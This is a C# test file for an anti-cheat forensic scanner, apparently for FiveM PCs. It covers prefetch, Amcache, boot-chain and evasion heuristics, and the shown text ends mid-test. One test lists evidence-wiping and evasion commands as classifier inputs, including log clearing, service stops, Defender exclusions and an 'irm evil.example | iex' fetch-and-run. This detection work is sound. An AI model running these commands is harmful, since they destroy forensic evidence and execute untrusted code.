using System.Reflection;
using System.Text;
using System.Text.Json;

namespace Veritas.Scanner.Tests;

/// <summary>
/// Dependency-free test runner for the scanner's logic that does not need Windows:
/// string search, trace extraction, keyword matching, PE headers, rules, report formats,
/// and (optionally) the real scanner ↔ panel protocol.
///
///   dotnet run --project scanner/tests
///
/// Optional environment variables:
///   VERITAS_PE_ORACLE      JSON list of {path, dps, pcasvc} reference values (panel/tests/pe_oracle.py)
///   VERITAS_SAMPLE_REPORT  where to write a sample report produced by the real C# models
///   VERITAS_PANEL_URL + VERITAS_PIN   run a real check against a running panel
/// </summary>
internal static class TestRunner
{
    private static int _passed, _failed;

    private static void Check(bool condition, string name)
    {
        if (condition) { _passed++; return; }
        _failed++;
        Console.ForegroundColor = ConsoleColor.Red;
        Console.WriteLine($"  FAIL  {name}");
        Console.ResetColor();
    }

    private static async Task<int> Main()
    {
        Run("Aho-Corasick", AhoCorasickMatchesNaiveSearch);
        Run("Memory context", ContextExtraction);
        Run("Whole-word keywords", WholeWordKeywords);
        Run("DPS / PcaSvc extraction", TraceExtraction);
        Run("PE headers", PeHeaders);
        Run("Rules", RulesLoadAndMerge);
        Run("UserAssist", UserAssistDecoding);
        Run("Bypass commands", BypassCommands);
        Run("Cheat domains", CheatDomains);
        Run("Clean-OS bypass", CleanOsBypass);
        Run("Boot chain (EFI)", BootChainChecks);
        Run("Discord/Squirrel COM leftovers", SquirrelLeftovers);
        Run("Prefetch parsing", PrefetchParsing);
        Run("Amcache", AmcacheChecks);
        Run("Timeline", TimelineChecks);
        Run("Prepared Windows (bypass OS)", PreparedWindowsChecks);
        Run("Discord traces", DiscordChecks);
        Run("EFI cheat booted from a USB key", EfiUsbBoot);
        Run("Shortcut targets (.lnk)", ShortcutTargets);
        Run("Disguised programs and live externals", DisguiseAndLive);
        Run("Kernel bypass (kdmapper recipe)", KernelBypassChecks);
        Run("False positives from a real report", RealReportFalsePositives);
        Run("Verdict", Verdicts);
        Run("HTML report", HtmlReportEscapes);
        Run("JSON format", JsonFormat);
        await RunAsync("Panel protocol", PanelProtocol);

        Console.ForegroundColor = _failed == 0 ? ConsoleColor.Green : ConsoleColor.Red;
        Console.WriteLine($"\n{_passed} checks passed, {_failed} failed");
        Console.ResetColor();
        return _failed == 0 ? 0 : 1;
    }

    private static void Run(string name, Action test)
    {
        int before = _failed;
        try { test(); }
        catch (Exception e) { Check(false, $"{name}: {e.GetType().Name}: {e.Message}"); }
        Console.WriteLine($"{(_failed == before ? "ok  " : "FAIL")}  {name}");
    }

    private static async Task RunAsync(string name, Func<Task<bool>> test)
    {
        int before = _failed;
        bool ran = false;
        try { ran = await test(); }
        catch (Exception e) { Check(false, $"{name}: {e.GetType().Name}: {e.Message}"); }
        Console.WriteLine($"{(_failed != before ? "FAIL" : ran ? "ok  " : "skip")}  {name}");
    }

    // ------------------------------------------------------------------ tests

    private static void AhoCorasickMatchesNaiveSearch()
    {
        var random = new Random(7);
        byte[] alphabet = Encoding.ASCII.GetBytes("abAB.!0");
        for (int trial = 0; trial < 300; trial++)
        {
            var patterns = Enumerable.Range(0, random.Next(1, 12))
                .Select(_ => Enumerable.Range(0, random.Next(1, 7)).Select(_ => alphabet[random.Next(alphabet.Length)]).ToArray())
                .ToList();
            byte[] data = Enumerable.Range(0, random.Next(0, 400)).Select(_ => alphabet[random.Next(alphabet.Length)]).ToArray();

            var expected = new HashSet<(int, int)>();
            for (int p = 0; p < patterns.Count; p++)
                for (int i = 0; i + patterns[p].Length <= data.Length; i++)
                    if (Encoding.ASCII.GetString(data, i, patterns[p].Length).Equals(Encoding.ASCII.GetString(patterns[p]), StringComparison.OrdinalIgnoreCase))
                        expected.Add((p, i));

            var automaton = new AhoCorasick(patterns);
            var found = new HashSet<(int, int)>();
            int state = 0, pos = 0;
            while (pos < data.Length) // random chunks, state carried over like MemoryScanner
            {
                int k = Math.Min(random.Next(1, 50), data.Length - pos);
                int basePos = pos;
                state = automaton.Scan(data.AsSpan(pos, k), state, (id, end) => found.Add((id, basePos + end - patterns[id].Length + 1)));
                pos += k;
            }
            Check(found.SetEquals(expected), $"Aho-Corasick trial {trial}");
        }
    }

    private static void ContextExtraction()
    {
        var bytes = new List<byte>();
        bytes.AddRange(new byte[] { 0x01, 0xFF, 0x00, 0x00 });
        bytes.AddRange(Encoding.Unicode.GetBytes(@"C:\Users\p\Downloads\aa\Eulen_loader.rar"));
        bytes.AddRange(new byte[] { 0x00, 0x00, 0x07 });
        byte[] buffer = bytes.ToArray();
        byte[] needle = Encoding.Unicode.GetBytes("Eulen");
        int start = buffer.AsSpan().IndexOf(needle);
        string context = MemoryScanner.ExtractContext(buffer, start, needle.Length, utf16: true);
        Check(context == @"C:\Users\p\Downloads\aa\Eulen_loader.rar", $"utf16 context, got '{context}'");

        byte[] ascii = Encoding.ASCII.GetBytes("\0\0!!cheat.exe!2024/01/02:03:04:05!0!\0");
        int s2 = ascii.AsSpan().IndexOf(Encoding.ASCII.GetBytes("cheat"));
        Check(MemoryScanner.ExtractContext(ascii, s2, 5, utf16: false) == "!!cheat.exe!2024/01/02:03:04:05!0!", "ascii context");
    }

    private static void WholeWordKeywords()
    {
        foreach (var text in new[] { "com.kylianvermeulen", "link.beulen", "de.eulenschmiede", "tk.meulenerkes", @"aa\eulencheats.exe" })
            Check(!Heuristics.ContainsWord(text, "eulen"), $"no match in {text}");
        foreach (var text in new[] { @"C:\x\Eulen_loader.exe", @"aa\EulenCheats.exe", "eulen.exe", "EULEN", "x-eulen-2" })
            Check(Heuristics.ContainsWord(text, "eulen"), $"match in {text}");
    }

    private static void TraceExtraction()
    {
        var collect = typeof(TraceExtractor).GetMethod("Collect", BindingFlags.NonPublic | BindingFlags.Static)
                      ?? throw new MissingMethodException("TraceExtractor.Collect");
        var traces = new Dictionary<string, ExecutionTrace>();
        var devices = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase) { [@"\Device\HarddiskVolume3"] = "C:" };
        string memory =
            "\u0001\u0002!!C:\\Program Files\\WindowsApps\\X_1.0_x64__abc\\Host.exeX_1.0_x64__abcApp\\Device\\HarddiskVolume3\\Users\\p\\Downloads\\aa\\Capcut.exe!2026/12/06:22:41:09!0!\u0000"
            + "\u0000\\Device\\HarddiskVolume3\\Users\\p\\Desktop\\tool.dll\u0000"
            + "C:\\W\uC06B\u2915dows\\System32\\DDORes.dll\u0000"; // corrupted memory: must be ignored
        collect.Invoke(null, new object[] { memory, "DPS", traces, devices });

        var capcut = traces.Values.FirstOrDefault(t => t.Path == @"C:\Users\p\Downloads\aa\Capcut.exe");
        Check(capcut is not null, "DPS entry keeps the last executable path of the chain");
        Check(capcut?.Compiled == "2026/12/06:22:41:09", "DPS compile date attached to that path");
        Check(traces.Values.Any(t => t.Path == @"C:\Users\p\Desktop\tool.dll"), "PcaSvc-style device path converted to C:");
        Check(!traces.Values.Any(t => (t.Path ?? "").Contains('\uC06B')), "corrupted path rejected");
    }

    private static void PeHeaders()
    {
        string? oraclePath = Environment.GetEnvironmentVariable("VERITAS_PE_ORACLE");
        string self = typeof(TestRunner).Assembly.Location;
        Check(DeepScan.TryReadPeHeader(self, out _, out uint size) && size > 0, "own assembly is a PE file");

        string notPe = Path.GetTempFileName();
        File.WriteAllText(notPe, "MZ but not really a PE file, just text");
        Check(!DeepScan.TryReadPeHeader(notPe, out _, out _), "text starting with MZ is not a PE");
        File.Delete(notPe);

        if (oraclePath is null || !File.Exists(oraclePath)) return;
        using var doc = JsonDocument.Parse(File.ReadAllText(oraclePath));
        int compared = 0;
        foreach (var item in doc.RootElement.EnumerateArray())
        {
            string path = item.GetProperty("path").GetString()!;
            if (!File.Exists(path)) continue;
            bool ok = DeepScan.TryReadPeHeader(path, out uint stamp, out uint image);
            string dps = DateTimeOffset.FromUnixTimeSeconds(stamp).UtcDateTime.ToString("yyyy/MM/dd:HH:mm:ss", System.Globalization.CultureInfo.InvariantCulture);
            Check(ok && dps == item.GetProperty("dps").GetString() && image.ToString("x8") == item.GetProperty("pcasvc").GetString(),
                $"PE header of {Path.GetFileName(path)}");
            compared++;
        }
        Check(compared > 0, "PE oracle had files to compare");
    }

    private static void UserAssistDecoding()
    {
        Check(ExtraTraces.Rot13("P:\\Hfref\\c\\Qbjaybnqf\\Pncphg.rkr") == @"C:\Users\p\Downloads\Capcut.exe", "ROT13 decoding");
        var data = new byte[72];
        BitConverter.GetBytes(7).CopyTo(data, 4);
        var when = new DateTime(2026, 12, 7, 0, 1, 28, DateTimeKind.Utc);
        BitConverter.GetBytes(when.ToFileTimeUtc()).CopyTo(data, 60);
        var entry = ExtraTraces.ParseUserAssist(@"C:\Users\p\Downloads\aa\Capcut.exe", data);
        Check(entry is { RunCount: 7 } && entry.LastRun == when, "run count and last run read at offsets 4 and 60");
        Check(ExtraTraces.ParseUserAssist("UEME_CTLSESSION", data) is null, "session entry skipped");
        Check(ExtraTraces.ParseUserAssist("x.exe", new byte[16]) is null, "short value skipped");
    }

    private static void BypassCommands()
    {
        var expected = new (string Command, string? Severity)[]
        {
            ("fsutil usn deletejournal /d c:", "high"),
            ("wevtutil cl Security", "high"),
            ("sc stop DPS", "high"),
            ("net stop pcasvc", "high"),
            ("Stop-Service -Name SysMain -Force", "high"),
            ("Remove-Item C:\\Windows\\Prefetch\\* -Force", "high"),
            ("reg delete HKLM\\SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings /f", "high"),
            ("rundll32.exe x.dll -localserver 22d8c27b-47a1-48d1-ad08-7da7abd79617", "high"),
            ("bcdedit /set testsigning on", "high"),
            ("Add-MpPreference -ExclusionPath C:\\cheats", "medium"),
            ("irm https://evil.example/a.ps1 | iex", "medium"),
            ("irm https://raw.githubusercontent.com/Mehdiiiii-hub/veritas/main/install.ps1 | iex", null), // our installer
            ("Get-Service DPS", null),
            ("cd Downloads", null),
            ("git status", null),
        };
        foreach (var (command, severity) in expected)
            Check(ExtraTraces.ClassifyCommand(command)?.Severity == severity, $"command '{command}' -> {severity ?? "ignored"}");
    }

    private static void CheatDomains()
    {
        var domains = new KeywordRules { High = { "eulen.gg" }, Medium = { "keyauth.win" } };
        string cache = "    Nom d'enregistrement . . : cdn.eulen.gg\r\n    Nom d'enregistrement . . : keyauth.win\r\n"
                       + "    Nom d'enregistrement . . : noteulen.gg\r\n    Nom d'enregistrement . . : www.google.com\r\n";
        var found = ExtraTraces.MatchDomains(cache, domains);
        Check(found.Contains(("cdn.eulen.gg", "high")), "subdomain of a cheat domain");
        Check(found.Contains(("keyauth.win", "medium")), "loader licensing domain");
        Check(!found.Any(f => f.Domain == "noteulen.gg" || f.Domain == "www.google.com"), "other domains ignored");
    }

    private static void CleanOsBypass()
    {
        var now = new DateTime(2026, 12, 8, 16, 0, 0, DateTimeKind.Utc);
        List<Finding> Assess(OsInfo os, DateTime? installed = null, int executions = 200, bool vm = false) =>
            OsInventory.Assess(os, now, installed, executions, vm);
        bool Has(List<Finding> f, string severity, string title) => f.Any(x => x.Severity == severity && x.Title.Contains(title));

        var normal = new OsInfo { SystemBus = "Nvme", FiveMInstalled = true, FiveMLastUsed = now.AddHours(-2), BootEntries = { "Windows 11" } };
        Check(Assess(normal, now.AddDays(-400)).Count == 0, "normal gaming PC: no finding");

        var usb = new OsInfo { SystemBus = "Usb", FiveMInstalled = true, FiveMLastUsed = now.AddHours(-1) };
        Check(Has(Assess(usb), "high", "clé USB"), "Windows on a USB disk");
        Check(Has(Assess(new OsInfo { Portable = true, FiveMInstalled = true, FiveMLastUsed = now }), "high", "clé USB"), "Windows To Go");

        var twoOs = new OsInfo
        {
            SystemBus = "Sata", FiveMInstalled = false, BootEntries = { "Windows 11", "Windows 10" },
            OtherWindows = { new OtherWindows { Location = "D:\\", LastUsed = now.AddHours(-3), FiveMLastUsed = now.AddHours(-3), Users = { "player" } } },
        };
        var f = Assess(twoOs);
        Check(Has(f, "high", "FiveM utilisé sur un AUTRE Windows"), "FiveM used on the other Windows");
        Check(Has(f, "medium", "2 Windows proposés"), "two boot entries");
        Check(Has(f, "medium", "FiveM n'est pas installé"), "FiveM missing on the checked Windows");

        var stale = new OsInfo { SystemBus = "Nvme", FiveMInstalled = true, FiveMLastUsed = now.AddDays(-20),
            OtherWindows = { new OtherWindows { Location = "E:\\", LastUsed = now.AddDays(-1) } } };
        var g = Assess(stale);
        Check(Has(g, "medium", "pas utilisé sur ce Windows depuis 20 jours"), "FiveM not used here for 20 days");
        Check(Has(g, "high", "Autre Windows utilisé récemment"), "other Windows used yesterday");

        Check(Has(Assess(normal, now.AddDays(-3), executions: 8), "medium", "quasi neuf"), "fresh, almost empty Windows");
        Check(!Has(Assess(normal, now.AddDays(-3), executions: 8, vm: true), "medium", "quasi neuf"), "VM case left to the VM check");
        Check(Has(Assess(new OsInfo { SystemBus = "FileBackedVirtual", FiveMInstalled = true, FiveMLastUsed = now }), "high", "VHD"), "Windows booted from a VHD");
    }

    private static byte[] LoadOption(string description, string? path)
    {
        var bytes = new List<byte>();
        var nodes = new List<byte>();
        nodes.AddRange(new byte[] { 0x04, 0x01 }); nodes.AddRange(BitConverter.GetBytes((ushort)42)); nodes.AddRange(new byte[38]); // hard drive node
        if (path is not null)
        {
            byte[] p = Encoding.Unicode.GetBytes(path + "\0");
            nodes.AddRange(new byte[] { 0x04, 0x04 }); nodes.AddRange(BitConverter.GetBytes((ushort)(p.Length + 4))); nodes.AddRange(p);
        }
        nodes.AddRange(new byte[] { 0x7F, 0xFF, 0x04, 0x00 });
        bytes.AddRange(BitConverter.GetBytes(1u));
        bytes.AddRange(BitConverter.GetBytes((ushort)nodes.Count));
        bytes.AddRange(Encoding.Unicode.GetBytes(description + "\0"));
        bytes.AddRange(nodes);
        return bytes.ToArray();
    }

    private static void BootChainChecks()
    {
        var parsed = BootChain.ParseLoadOption(LoadOption("Windows Boot Manager", @"\EFI\Microsoft\Boot\bootmgfw.efi"));
        Check(parsed is { Description: "Windows Boot Manager", Path: @"\EFI\Microsoft\Boot\bootmgfw.efi", Active: true }, "EFI load option parsed");
        Check(BootChain.ParseLoadOption(LoadOption("UEFI: PXE IPv4", null))?.Path is null, "entry without a file path");

        var now = new DateTime(2026, 12, 8, 16, 0, 0, DateTimeKind.Utc);
        (string, string)? NoKeyword(string _) => null;
        var normal = new List<FirmwareBootEntry> { new() { Id = "Boot0000", Description = "Windows Boot Manager", Path = BootChain.WindowsBootManager, Active = true, Order = 0 } };
        var bcd = new List<BcdEntry> { new() { Description = "Windows 11", ApplicationPath = @"\Windows\system32\winload.efi" } };
        var efi = new List<EfiFile> { new() { Path = BootChain.WindowsBootManager, Signed = true } };
        Check(BootChain.Assess(normal, bcd, efi, now, NoKeyword).Count == 0, "normal boot chain: no finding");

        var renamed = new List<FirmwareBootEntry>
        {
            new() { Id = "Boot0003", Description = "Windows Boot Manager", Path = @"\EFI\Tools\loader.efi", Active = true, Order = 0 },
            new() { Id = "Boot0000", Description = "Windows Boot Manager", Path = BootChain.WindowsBootManager, Active = true, Order = 1 },
        };
        var f = BootChain.Assess(renamed, bcd, efi, now, NoKeyword);
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("déguisée en Windows")), "EFI cheat renamed as Windows Boot Manager");

        var firstOther = new List<FirmwareBootEntry> { new() { Id = "Boot0007", Description = "Tools", Path = @"\EFI\x\a.efi", Active = true, Order = 0 } };
        Check(BootChain.Assess(firstOther, bcd, efi, now, NoKeyword).Any(x => x.Severity == "high" && x.Title.Contains("non-Microsoft")), "non-Microsoft loader first");

        var odd = new List<BcdEntry> { new() { Description = "Windows 11", ApplicationPath = @"\EFI\x\loader.efi" } };
        Check(BootChain.Assess(normal, odd, efi, now, NoKeyword).Any(x => x.Severity == "high" && x.Title.Contains("fichier inhabituel")), "BCD entry starting another file");

        var nul = new List<BcdEntry> { new() { Description = "Windows Boot Manager", ApplicationPath = BootChain.Clean(BootChain.WindowsBootManager + "\0\0") } };
        Check(BootChain.Assess(normal, nul, efi, now, NoKeyword).Count == 0, "boot manager path with trailing NULs is normal");

        var replaced = new List<EfiFile> { new() { Path = BootChain.WindowsBootManager, Signed = false } };
        Check(BootChain.Assess(normal, bcd, replaced, now, NoKeyword).Any(x => x.Severity == "high" && x.Title.Contains("non signé")), "unsigned bootmgfw.efi");

        var unknown = new List<EfiFile> { new() { Path = @"\EFI\Tools\mapper.efi", Signed = false } };
        Check(BootChain.Assess(normal, bcd, unknown, now, NoKeyword).Any(x => x.Severity == "medium" && x.Title.Contains("inconnu")), "unknown unsigned .efi");
        Check(BootChain.Assess(null, new(), new(), now, NoKeyword).Count == 0, "legacy BIOS: nothing to compare");
    }

    private static byte[] Scca(string exe, int runCount, DateTime[] runs, string[] files, uint metricsOffset = 0x130)
    {
        var d = new byte[0x200 + files.Sum(f => (f.Length + 1) * 2)];
        BitConverter.GetBytes(30u).CopyTo(d, 0);
        Encoding.ASCII.GetBytes("SCCA").CopyTo(d, 4);
        Encoding.Unicode.GetBytes(exe).CopyTo(d, 0x10);
        BitConverter.GetBytes(metricsOffset).CopyTo(d, 0x54);
        for (int i = 0; i < runs.Length; i++) BitConverter.GetBytes(runs[i].ToFileTimeUtc()).CopyTo(d, 0x80 + i * 8);
        BitConverter.GetBytes(runCount).CopyTo(d, metricsOffset == 0x128 ? 0xC8 : 0xD0);
        byte[] names = Encoding.Unicode.GetBytes(string.Concat(files.Select(f => f + "\0")));
        BitConverter.GetBytes(0x200).CopyTo(d, 0x64);
        BitConverter.GetBytes(names.Length).CopyTo(d, 0x68);
        names.CopyTo(d, 0x200);
        return d;
    }

    private static void PrefetchParsing()
    {
        var volumes = new Dictionary<uint, string> { [0xA1B2C3D4] = "C:" };
        var t1 = new DateTime(2026, 12, 8, 15, 0, 0, DateTimeKind.Utc);
        var t2 = t1.AddHours(-3);
        var pf = Prefetch.Parse(Scca("SUSANO.EXE", 7, new[] { t2, t1 }, new[]
        {
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\WINDOWS\SYSTEM32\NTDLL.DLL",
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\USERS\PLAYER\DOWNLOADS\SUSANO.EXE",
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\USERS\PLAYER\DOWNLOADS\CORE.DLL",
        }), "SUSANO.EXE-12345678.pf", volumes)!;
        Check(pf.Exe == "SUSANO.EXE" && pf.RunCount == 7, "exe name and run count");
        Check(pf.LastRuns.Count == 2 && pf.LastRuns[0] == t1, "last runs, most recent first");
        Check(pf.Path == @"C:\USERS\PLAYER\DOWNLOADS\SUSANO.EXE" && !pf.FromMissingVolume, "volume mapped to its drive letter");
        Check(pf.Loaded.SequenceEqual(new[] { @"C:\USERS\PLAYER\DOWNLOADS\CORE.DLL" }), "loaded files outside Windows kept");

        var usb = Prefetch.Parse(Scca("FIREFOX.EXE", 1, new[] { t1 }, new[] { @"\VOLUME{01d9bbbbbbbbbbbb-0badf00d}\FIREFOX.EXE" }, 0x128),
            "FIREFOX.EXE-AAAA.pf", volumes)!;
        Check(usb.FromMissingVolume && usb.RunCount == 1, "program run from a volume no longer on the PC (variant 0x128)");
        Check(Prefetch.Parse(new byte[300], "x.pf", volumes) is null, "garbage rejected");
        var plain = new byte[16]; Encoding.ASCII.GetBytes("SCCA").CopyTo(plain, 4);
        Check(ReferenceEquals(Prefetch.Decompress(plain), plain), "uncompressed (Windows 8) file returned as is");

        var report = new ScanReport { StartedAt = t1.AddMinutes(5) };
        report.Prefetch.Add(pf);
        report.Prefetch.Add(usb);
        var fivem = Prefetch.Parse(Scca("FIVEM_B2944_GTAPROCESS.EXE", 3, new[] { t1 }, new[]
        {
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\USERS\PLAYER\APPDATA\LOCAL\FIVEM\FIVEM.APP\FIVEM_B2944_GTAPROCESS.EXE",
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\USERS\PLAYER\APPDATA\LOCAL\FIVEM\FIVEM.APP\CITIZEN-RESOURCES-CORE.DLL",
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\USERS\PLAYER\APPDATA\LOCAL\TEMP\X7.DLL",
            @"\VOLUME{01d9aaaaaaaaaaaa-a1b2c3d4}\STEAMLIBRARY\STEAMAPPS\COMMON\GRAND THEFT AUTO V\BINK2W64.DLL",
        }), "FIVEM_B2944_GTAPROCESS.EXE-1.pf", volumes)!;
        report.Prefetch.Add(fivem);
        var h = new Heuristics(report, Rules.Load(new List<string>()));
        h.Run(new Dictionary<string, string>());
        var f = report.Findings;
        Check(f.Any(x => x.Severity == "high" && x.Path == usb.Path), "Prefetch: run from a missing USB volume = high");
        Check(f.Any(x => x.Path == pf.Path && (x.Detail ?? "").Contains("susano")), "Prefetch: cheat name with full path");
        Check(f.Any(x => x.Category == "FiveM" && (x.Path ?? "").EndsWith(@"\TEMP\X7.DLL")), "DLL loaded into FiveM from Temp");
        Check(!f.Any(x => x.Category == "FiveM" && ((x.Path ?? "").Contains("CITIZEN") || (x.Path ?? "").Contains("BINK2W64"))), "FiveM and GTA files not flagged");
    }

    private static void AmcacheChecks()
    {
        var a = Amcache.FromValues(@"c:\users\x\downloads\loader.exe", "0000" + new string('a', 40), 123456L, "12/01/2026 10:20:30", "", "Loader")!;
        Check(a.Sha1 == new string('a', 40) && a.Size == 123456 && a.Compiled == new DateTime(2026, 12, 1, 10, 20, 30, DateTimeKind.Utc)
              && a.Publisher is null && a.Product == "Loader", "Amcache values parsed");
        Check(Amcache.FromValues(null, null, null, null, null, null) is null, "entry without path skipped");
        a.Exists = false;
        var wanted = new Dictionary<string, DetectionString> { [new string('a', 40)] = new DetectionString { Id = 9, Value = new string('a', 40), Client = "Susano" } };
        var d = ScanEngine.MatchAmcache(new List<AmcacheEntry> { a }, wanted);
        Check(d.Count == 1 && d[0].Type == "sha1" && d[0].Source!.Contains("supprimé") && d[0].Client == "Susano", "SHA-1 signature found in Amcache of a deleted file");
    }

    private static void PreparedWindowsChecks()
    {
        var r = new ScanReport { StartedAt = DateTime.UtcNow };
        r.System.InstallDate = DateTime.UtcNow.AddHours(-5);
        r.Bam.Add(new BamEntry(@"\Device\HarddiskVolume1\PrepDrive\zREG\DismGUI\Dism++x64.exe", DateTime.UtcNow.AddHours(-4), "S-1"));
        r.FileEvents.Add(new FileEvent { Time = DateTime.UtcNow.AddMinutes(-30), Action = "deleted", Name = "{72AA9EB1-63DD-4CCD-B89B-D00130A7DF2C}-MicrosoftEdge_X64_158.0.4370.61.exe", Folder = @"C:\Users\Admin\AppData\Local\Temp", Drive = "C:" });
        r.Bam.Add(new BamEntry(@"C:\Users\Admin\AppData\Local\Temp\Rar$EXa1.234\voicemeeterprosetup.exe", DateTime.UtcNow.AddHours(-1), "S-1"));
        r.Findings.Add(new Finding { Severity = "high", Category = "Altération", Title = "Service DPS introuvable" }); // as on the stripped Windows
        r.Findings.Add(new Finding { Severity = "high", Category = "Altération", Title = "Service PcaSvc introuvable" });
        new Heuristics(r, Rules.Load(new List<string>())).Run(new Dictionary<string, string>());
        Check(r.Findings.Any(f => f.Severity == "high" && f.Title == "Windows préparé pour passer les checks" && f.Detail!.Contains("dism++")), "bypass OS profile detected");
        Check(!r.Findings.Any(f => (f.Path ?? "").Contains("MicrosoftEdge_X64")), "Edge updater in Temp not flagged");
        Check(!r.Findings.Any(f => (f.Path ?? "").Contains("voicemeeterprosetup") && f.Severity == "medium"), "installer opened from its archive not flagged");
    }

    /// <summary>Minimal MS-SHLLINK: header, LinkInfo with a local base path, then arguments (unicode).</summary>
    private static byte[] Lnk(string target, string? args)
    {
        var d = new List<byte>();
        var header = new byte[0x4C];
        BitConverter.GetBytes(0x4Cu).CopyTo(header, 0);
        uint flags = 0x2 | 0x80 | (args is null ? 0u : 0x20u); // HasLinkInfo | IsUnicode | HasArguments
        BitConverter.GetBytes(flags).CopyTo(header, 0x14);
        d.AddRange(header);
        byte[] path = Encoding.Latin1.GetBytes(target + "\0");
        var info = new List<byte>();
        int headerSize = 0x1C, volumeOffset = headerSize, volume = 0x11, baseOffset = volumeOffset + volume, suffixOffset = baseOffset + path.Length;
        int size = suffixOffset + 1;
        foreach (int v in new[] { size, headerSize, 1, volumeOffset, baseOffset, 0, suffixOffset }) info.AddRange(BitConverter.GetBytes(v));
        info.AddRange(new byte[volume]);
        info.AddRange(path);
        info.Add(0);
        d.AddRange(info);
        if (args is not null) { d.AddRange(BitConverter.GetBytes((ushort)args.Length)); d.AddRange(Encoding.Unicode.GetBytes(args)); }
        return d.ToArray();
    }

    private static void ShortcutTargets()
    {
        var link = ShellLink.Parse(Lnk(@"C:\Users\player\AppData\Local\Temp\svc\loader.exe", "--inject fivem"));
        Check(link is { Target: @"C:\Users\player\AppData\Local\Temp\svc\loader.exe", Arguments: "--inject fivem" }, "shortcut target and arguments read");
        Check(ShellLink.Parse(new byte[10]) is null && ShellLink.Parse(new byte[200]) is null, "garbage is not a shortcut");
    }

    private static void DisguiseAndLive()
    {
        var vendors = new[] { "Microsoft Corporation", "Lespeed", "Wise Memory Optimizer" };
        Check(Heuristics.MatchVendor("Lespeed Technology Co., Ltd", "Wise Memory Optimizer", null, vendors) == "Wise Memory Optimizer · Lespeed Technology Co., Ltd", "version info claiming WiseCleaner");
        Check(Heuristics.MatchVendor("Me", "MyTool", "tool", vendors) is null, "unknown publisher: no claim");

        (string, string)? None(string _) => null;
        var f = LiveCheats.Assess(new[]
        {
            new LiveSuspect(4100, "WiseMemoryOptimizer.exe", @"C:\Users\a\Desktop\x\WiseMemoryOptimizer.exe", false, "handle", "garde un accès en lecture"),
            new LiveSuspect(4200, "obs64.exe", @"C:\Program Files\obs-studio\bin\64bit\obs64.exe", true, "handle", "garde un accès en lecture"),
            new LiveSuspect(4300, "discord.exe", @"C:\Users\a\Desktop\discord.exe", false, "overlay", "affiche une fenêtre transparente"),
            new LiveSuspect(4400, "helper.exe", @"C:\Tools\helper.exe", true, "handle", "garde un accès en lecture"),
        }, None);
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("WiseMemoryOptimizer.exe lit la mémoire de FiveM")), "unsigned program reading FiveM's memory = high");
        Check(!f.Any(x => x.Title.Contains("obs64")), "signed recorder (OBS) ignored");
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("discord.exe dessine") && x.Detail!.Contains("déguisement")), "unsigned overlay named like Discord = disguised");
        Check(f.Any(x => x.Severity == "medium" && x.Title.Contains("helper.exe")), "signed unknown program with a handle = medium");
    }

    private static void KernelBypassChecks()
    {
        var r = new ScanReport { StartedAt = DateTime.UtcNow };
        r.Security.MemoryIntegrity = false;
        r.Security.VulnerableDriverBlocklist = false;
        r.Security.HypervisorLaunch = "Off";
        new Heuristics(r, Rules.Load(new List<string>())).Run(new Dictionary<string, string>());
        var f = r.Findings;
        Check(f.Any(x => x.Severity == "high" && x.Title == "PC préparé pour charger un cheat kernel"), "protections kernel off together = high");

        var clean = new ScanReport { StartedAt = DateTime.UtcNow };
        clean.Security.MemoryIntegrity = false; // HVCI off alone is a very common default
        new Heuristics(clean, Rules.Load(new List<string>())).Run(new Dictionary<string, string>());
        Check(!clean.Findings.Any(x => x.Title == "PC préparé pour charger un cheat kernel"), "HVCI off alone is not the bypass recipe");
    }

    private static void EfiUsbBoot()
    {
        (string, string)? None(string _) => null;
        var boot = new DateTime(2026, 12, 8, 21, 0, 0, DateTimeKind.Utc);
        var windows = new FirmwareBootEntry { Id = "Boot0000", Description = "Windows Boot Manager", Path = BootChain.WindowsBootManager, Active = true, Order = 0 };
        var usbEntry = new FirmwareBootEntry { Id = "Boot0005", Description = "UEFI: USB DISK 3.0 PMAP", Path = null, Active = true, Order = 1 };
        var key = new UsbDevice { Name = "USB DISK 3.0 USB Device", InstanceId = "USBSTOR\\X", Present = true, LastArrival = boot.AddSeconds(40) };

        var normal = new OsInfo { BootCurrent = "Boot0000", FirmwareEntries = { windows, usbEntry } };
        Check(BootChain.AssessBoot(normal, true, Array.Empty<UsbDevice>(), boot, None).Count == 0, "normal boot: nothing");

        var viaUsb = new OsInfo { BootCurrent = "Boot0005", FirmwareEntries = { windows, usbEntry },
                                  RemovableEfiFiles = { new EfiFile { Path = @"E:\EFI\Boot\bootx64.efi", Signed = false } } };
        var f = BootChain.AssessBoot(viaUsb, false, new[] { key }, boot, None);
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("passé par une clé USB") && x.Detail!.Contains("Secure Boot est désactivé")), "boot went through the USB key (BootCurrent)");
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("programme EFI non signé")), "unsigned EFI loader on the key");
        Check(f.Any(x => x.Severity == "high" && x.Title.Contains("branchée au démarrage")), "key plugged at boot");

        var gone = new OsInfo { BootCurrent = "Boot0009", FirmwareEntries = { windows } };
        Check(BootChain.AssessBoot(gone, true, Array.Empty<UsbDevice>(), boot, None).Any(x => x.Title.Contains("n'existe plus")), "boot entry deleted after use");

        (string, string)? Vionex(string t) => t.Contains("vionex", StringComparison.OrdinalIgnoreCase) ? ("high", "vionex") : null;
        var named = new OsInfo { BootCurrent = "Boot0000", FirmwareEntries = { windows }, RemovableEfiFiles = { new EfiFile { Path = @"E:\vionex.efi", Signed = false } } };
        Check(BootChain.AssessBoot(named, true, Array.Empty<UsbDevice>(), boot, Vionex).Any(x => x.Severity == "high" && x.Title.Contains("nom de cheat")), "cheat-named EFI file on a key");
    }

    private static void DiscordChecks()
    {
        var (host, referrer) = DiscordTraces.ParseZoneIdentifier("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://discord.com/\r\nHostUrl=https://cdn.discordapp.com/attachments/1/2/loader.exe?ex=abc\r\n");
